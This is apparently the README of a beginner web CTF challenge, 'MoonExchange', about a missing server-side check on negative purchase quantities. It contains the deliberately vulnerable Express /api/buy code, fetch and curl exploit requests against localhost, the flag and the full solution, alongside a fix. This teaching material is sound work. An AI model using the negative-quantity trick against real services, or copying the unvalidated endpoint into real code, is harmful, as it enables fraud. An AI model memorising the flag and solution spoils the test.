# 🌙 The "Stonks" Market - MoonExchange CTF Challenge

```
███╗   ███╗ ██████╗  ██████╗ ███╗   ██╗███████╗██╗  ██╗ ██████╗██╗  ██╗ █████╗ ███╗   ██╗ ██████╗ ███████╗
████╗ ████║██╔═══██╗██╔═══██╗████╗  ██║██╔════╝╚██╗██╔╝██╔════╝██║  ██║██╔══██╗████╗  ██║██╔════╝ ██╔════╝
██╔████╔██║██║   ██║██║   ██║██╔██╗ ██║█████╗   ╚███╔╝ ██║     ███████║███████║██╔██╗ ██║██║  ███╗█████╗  
██║╚██╔╝██║██║   ██║██║   ██║██║╚██╗██║██╔══╝   ██╔██╗ ██║     ██╔══██║██╔══██║██║╚██╗██║██║   ██║██╔══╝  
██║ ╚═╝ ██║╚██████╔╝╚██████╔╝██║ ╚████║███████╗██╔╝ ██╗╚██████╗██║  ██║██║  ██║██║ ╚████║╚██████╔╝███████╗
╚═╝     ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚══════╝
```

## 📋 Challenge Information

| Field | Value |
|-------|-------|
| **Difficulty** | EASY |
| **Category** | Web - Business Logic Flaw |
| **Points** | 100-200 (suggested) |
| **Author** | CTF Creator |
| **Flag** | `CTF{n3v3r_trust_cl13nt_s1d3_v4l1d4t10n_0xDEAD}` |

---

## 🚀 Quick Start

### Prerequisites
- Node.js 18+ 
- npm

### Installation & Run
```bash
cd EASY/1
npm install
npm start
```

Access the challenge at: **http://localhost:3000**

---

## 📖 Challenge Scenario

> *Welcome to **MoonExchange** - the hottest crypto exchange in the galaxy!*
>
> *You've just created an account and received a signup bonus of **$10** in $MOON tokens. 
> Everyone's talking about the legendary **Golden Flag NFT** - a one-of-a-kind digital treasure 
> worth **$1,000,000**.*
>
> *Your mission: Acquire the Golden Flag NFT by any means necessary.*
>
> *Hint: In the world of trading, not all transactions are validated equally...*

---

## 🎯 How This Challenge Works

### What the Player Sees:
1. A terminal-themed crypto trading dashboard
2. Starting balance of **$10**
3. Ability to **buy/sell DogeCoins** at $10 each
4. A shop with the **Golden Flag NFT** priced at **$1,000,000**

### The Skill Required:

This challenge tests the player's ability to:

1. **Recognize client-side vs server-side validation** - The UI only allows positive numbers, but what about the API directly?

2. **Use browser DevTools or a proxy** - Players must intercept/modify HTTP requests (Burp Suite, browser Network tab, curl)

3. **Understand business logic** - Realize that the math `balance - (price × quantity)` can be exploited when quantity is negative

4. **Observe asymmetric validation** - Notice that the SELL endpoint properly validates input, but the BUY endpoint doesn't (intentional hint)

### Why It's Not AI-Solvable or Copy-Paste:

- The vulnerability requires **manual interaction** with the API
- Players must **modify HTTP requests** which AI can't do from reading code
- The solution requires **understanding the math**, not just pattern matching
- There's no direct "exploit code" to copy - players must craft their own request

---

## 🔍 Vulnerability Deep Dive

### The Bug: Missing Server-Side Input Validation

**Vulnerable Code in `/api/buy`:**
```javascript
app.post('/api/buy', (req, res) => {
    const { item, quantity } = req.body;
    
    // ❌ No validation that quantity is positive!
    const cost = DOGE_PRICE * quantity;  // 10 × (-100000) = -1,000,000
    
    if (user.balance < cost) {           // 10 < -1,000,000 = FALSE (10 is greater!)
        return res.status(400).json({ error: 'Insufficient funds!' });
    }
    
    const newBalance = user.balance - cost;  // 10 - (-1,000,000) = 1,000,010
    //...
});
```

**The Math:**
```
quantity = -100000
cost = 10 × -100000 = -$1,000,000
newBalance = $10 - (-$1,000,000) = $10 + $1,000,000 = $1,000,010
```

**Contrast with `/api/sell` (properly secured):**
```javascript
app.post('/api/sell', (req, res) => {
    const { quantity } = req.body;
    
    // ✅ Proper validation
    if (!Number.isInteger(quantity) || quantity <= 0) {
        return res.status(400).json({ error: 'Invalid quantity' });
    }
    //...
});
```

---

## 🎮 Solution Walkthrough

### Step 1: Explore the Application
- Open the site, observe the terminal-style interface
- Note starting balance ($10) and the NFT price ($1,000,000)
- Try clicking "ACQUIRE_NFT" - get an error about insufficient funds

### Step 2: Analyze the Trading Feature
- Try buying 1 DogeCoin normally - it works, balance becomes $0
- Reset the wallet and think about how to get more money

### Step 3: Inspect Network Requests
- Open Browser DevTools → Network tab
- Buy 1 DogeCoin and observe the request:
  ```
  POST /api/buy
  {"item":"doge","quantity":1}
  ```

### Step 4: Craft the Exploit
Using DevTools Console, curl, or Burp Suite:

**Option A: Browser Console**
```javascript
fetch('/api/buy', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({item: 'doge', quantity: -100000})
}).then(r => r.json()).then(console.log);
```

**Option B: curl**
```bash
curl -X POST http://localhost:3000/api/buy \
  -H "Content-Type: application/json" \
  -d '{"item":"doge","quantity":-100000}' \
  -c cookies.txt -b cookies.txt
```

### Step 5: Profit!
- Refresh the page - balance is now over $1,000,000
- Click "ACQUIRE_NFT" to purchase the Golden Flag
- The flag is revealed: `CTF{n3v3r_trust_cl13nt_s1d3_v4l1d4t10n_0xDEAD}`

---

## 📚 Learning Objectives

After solving this challenge, players will understand:

1. **Client-side validation is not security** - HTML/JS validation can always be bypassed
2. **Always validate on the server** - Every input that arrives at your API could be malicious
3. **Business logic bugs** - Code can be syntactically correct but logically flawed
4. **Defense in depth** - Multiple layers of validation are better than one
5. **Asymmetric security** - One secure endpoint doesn't mean all are secure

---

## 🛡️ The Fix

For educational purposes, here's how to properly secure the `/api/buy` endpoint:

```javascript
app.post('/api/buy', (req, res) => {
    const { item, quantity } = req.body;
    
    // ✅ Validate item
    if (item !== 'doge') {
        return res.status(400).json({ error: 'Invalid item' });
    }
    
    // ✅ Validate quantity is a positive integer
    if (!Number.isInteger(quantity) || quantity <= 0) {
        return res.status(400).json({ error: 'Quantity must be a positive integer' });
    }
    
    // ✅ Optional: Set reasonable limits
    if (quantity > 1000000) {
        return res.status(400).json({ error: 'Quantity exceeds maximum limit' });
    }
    
    const cost = DOGE_PRICE * quantity;
    // ... rest of the code
});
```

---

## 🗂️ File Structure

```
EASY/1/
├── package.json          # Node.js dependencies
├── server.js             # Express backend with vulnerable endpoint
├── README.md             # This file
└── public/
    ├── index.html        # Terminal-style dashboard UI
    ├── style.css         # Hacker/CTF aesthetic styles
    └── app.js            # Frontend JavaScript
```

---

## 🏷️ Tags

`web` `business-logic` `input-validation` `easy` `beginner-friendly`
